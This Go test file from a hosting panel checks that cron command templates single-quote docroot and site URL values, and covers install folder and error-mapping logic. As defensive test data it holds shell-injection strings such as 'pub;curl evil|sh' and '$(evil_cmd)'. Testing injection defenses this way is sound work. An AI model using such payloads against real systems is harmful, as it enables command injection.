package account

import (
	"context"
	"database/sql"
	"errors"
	"fmt"
	"net/http"
	"strings"
	"testing"

	"github.com/lib/pq"
	"github.com/stretchr/testify/assert"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	"github.com/pidginhost/ph-panel/core/internal/models"
	"github.com/pidginhost/ph-panel/core/internal/service"
)

// TestShellSingleQuote verifies the shellSingleQuote helper.
func TestShellSingleQuote(t *testing.T) {
	tests := []struct {
		input string
		want  string
	}{
		{"simple", "'simple'"},
		{"/home/alice/public_html/blog", "'/home/alice/public_html/blog'"},
		// Embedded single quote: a'b → 'a'\''b'
		{"a'b", "'a'\\''b'"},
		// Shell metacharacters must be inside the quotes (inert).
		{"pub;curl evil|sh", "'pub;curl evil|sh'"},
		{"$(evil)", "'$(evil)'"},
		{"a`b`c", "'a`b`c'"},
		{"a&&b", "'a&&b'"},
		{"a||b", "'a||b'"},
		// Empty string.
		{"", "''"},
	}
	for _, tc := range tests {
		got := shellSingleQuote(tc.input)
		if got != tc.want {
			t.Errorf("shellSingleQuote(%q) = %q, want %q", tc.input, got, tc.want)
		}
	}
}

// TestRenderCronCommand_NormalDocroot verifies that a clean docroot is quoted and
// substituted correctly.
func TestRenderCronCommand_NormalDocroot(t *testing.T) {
	cmd := "wp cron event run --due-now --path={{ docroot }}"
	result := renderCronCommand(cmd, "/home/alice/public_html/blog", "https://example.com")
	want := "wp cron event run --due-now --path='/home/alice/public_html/blog'"
	if result != want {
		t.Errorf("got %q, want %q", result, want)
	}
}

// TestRenderCronCommand_MetacharsQuoted verifies that shell metacharacters in
// the docroot end up INSIDE the single quotes and do NOT appear unquoted in the
// rendered command (so the shell cannot interpret them as operators).
func TestRenderCronCommand_MetacharsQuoted(t *testing.T) {
	evilDocroot := "pub;curl evil|sh"
	cmd := "wp cron event run --due-now --path={{ docroot }}"
	result := renderCronCommand(cmd, evilDocroot, "https://example.com")

	// The rendered string must contain the evil payload wrapped in single quotes.
	if !strings.Contains(result, "--path='pub;curl evil|sh'") {
		t.Errorf("metacharacters must be inside single quotes; got: %q", result)
	}

	// No unquoted shell metacharacters must appear after --path=
	// i.e. the semicolon, pipe, $( etc. must be enclosed in '...'
	// Strategy: strip the known safe prefix, then check what follows.
	after, found := strings.CutPrefix(result, "wp cron event run --due-now --path=")
	if !found {
		t.Fatalf("prefix not found in result: %q", result)
	}
	// after must start with a single quote.
	if !strings.HasPrefix(after, "'") {
		t.Errorf("value after --path= must start with single quote; got: %q", after)
	}

	// Additional metacharacter inputs.
	for _, evil := range []string{
		"$(evil_cmd)",
		"a`echo pwned`b",
		"x&&bad",
		"x||bad",
	} {
		r := renderCronCommand("--path={{ docroot }}", evil, "https://example.com")
		if !strings.HasPrefix(r, "--path='") {
			t.Errorf("metachar %q: result must start with --path='; got %q", evil, r)
		}
		if !strings.HasSuffix(r, "'") {
			t.Errorf("metachar %q: result must end with single quote; got %q", evil, r)
		}
	}
}

// TestRenderCronCommand_SingleQuoteInDocroot verifies that a docroot containing
// a literal single quote is correctly escaped as '\”.
func TestRenderCronCommand_SingleQuoteInDocroot(t *testing.T) {
	docroot := "a'b"
	cmd := "--path={{ docroot }}"
	result := renderCronCommand(cmd, docroot, "")
	// a'b → 'a'\''b'
	if !strings.Contains(result, `'a'\''b'`) {
		t.Errorf("single quote in docroot must be escaped as '\\''; got: %q", result)
	}
}

// TestRenderCronCommand_SiteURL verifies that {{ site.url }} is also quoted.
func TestRenderCronCommand_SiteURL(t *testing.T) {
	cmd := "curl {{ site.url }}/wp-cron.php"
	result := renderCronCommand(cmd, "/home/u/public_html", "https://example.com")
	if !strings.Contains(result, "'https://example.com'") {
		t.Errorf("site.url must be single-quoted; got: %q", result)
	}
}

// TestRenderCronCommand_NoSpacedVariant verifies the no-space variant {{docroot}}.
func TestRenderCronCommand_NoSpacedVariant(t *testing.T) {
	cmd := "wp cron event run --path={{docroot}}"
	result := renderCronCommand(cmd, "/home/u/public_html", "https://example.com")
	want := "wp cron event run --path='/home/u/public_html'"
	if result != want {
		t.Errorf("got %q, want %q", result, want)
	}
}

// installFolder trusts a recorded folder for a domain install, the
// subdomain's folder for a subdomain install, and nothing else.
func TestInstallFolder(t *testing.T) {
	folder := func(s string) *string { return &s }
	sub := &models.Subdomain{DocumentRoot: "public_html/shop"}
	for _, tc := range []struct {
		name      string
		row       *models.InstalledApp
		sub       *models.Subdomain
		want      string
		wantKnown bool
	}{
		{"domain, recorded", &models.InstalledApp{DocumentRoot: folder("public_html/blog")}, nil, "public_html/blog", true},
		{"domain, recorded empty", &models.InstalledApp{DocumentRoot: folder("")}, nil, "", true},
		{"domain, unknown", &models.InstalledApp{}, nil, "", false},
		{"subdomain, recorded", &models.InstalledApp{DocumentRoot: folder("public_html/shop")}, sub, "public_html/shop", true},
		{"subdomain, not recorded", &models.InstalledApp{}, sub, "public_html/shop", true},
		{"subdomain, recorded elsewhere", &models.InstalledApp{DocumentRoot: folder("public_html")}, sub, "", false},
		{"subdomain without a folder", &models.InstalledApp{}, &models.Subdomain{}, "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, known := installFolder(tc.row, tc.sub)
			if got != tc.want || known != tc.wantKnown {
				t.Fatalf("installFolder = (%q, %v), want (%q, %v)", got, known, tc.want, tc.wantKnown)
			}
		})
	}
}

// Only a static site refuses an install row as static_site_enabled; a
// failed lookup or insert is the panel's fault.
func TestInstallRowError(t *testing.T) {
	for _, tc := range []struct {
		err    error
		status int
		code   string
	}{
		{service.ErrStaticSiteEnabled, http.StatusConflict, "static_site_enabled"},
		{fmt.Errorf("insert: %w", service.ErrStaticSiteEnabled), http.StatusConflict, "static_site_enabled"},
		{&pq.Error{Code: "23505"}, http.StatusConflict, "install_already_exists_at_path"},
		{errors.New("connection reset"), http.StatusInternalServerError, "install_record_failed"},
		{sql.ErrConnDone, http.StatusInternalServerError, "install_record_failed"},
	} {
		status, code := installRowError(tc.err)
		assert.Equal(t, tc.status, status, tc.err.Error())
		assert.Equal(t, tc.code, code, tc.err.Error())
	}
}

// Only an answer in which the node itself said no proves that it did not
// start the install; every other error may come after the node took it.
func TestInstallMayHaveStarted(t *testing.T) {
	for code, want := range map[codes.Code]bool{
		codes.InvalidArgument:    false,
		codes.FailedPrecondition: false,
		codes.NotFound:           false,
		codes.AlreadyExists:      false,
		codes.PermissionDenied:   false,
		codes.Unauthenticated:    false,
		codes.Unimplemented:      false,
		codes.OutOfRange:         false,
		codes.Aborted:            false,
		codes.Canceled:           true,
		codes.DeadlineExceeded:   true,
		codes.Unknown:            true,
		codes.Unavailable:        true,
		codes.Internal:           true,
		codes.DataLoss:           true,
		codes.ResourceExhausted:  true,
	} {
		assert.Equal(t, want, installMayHaveStarted(status.Error(code, "x")), code.String())
	}
	assert.True(t, installMayHaveStarted(errors.New("not a status")))
	assert.True(t, installMayHaveStarted(context.DeadlineExceeded))
}
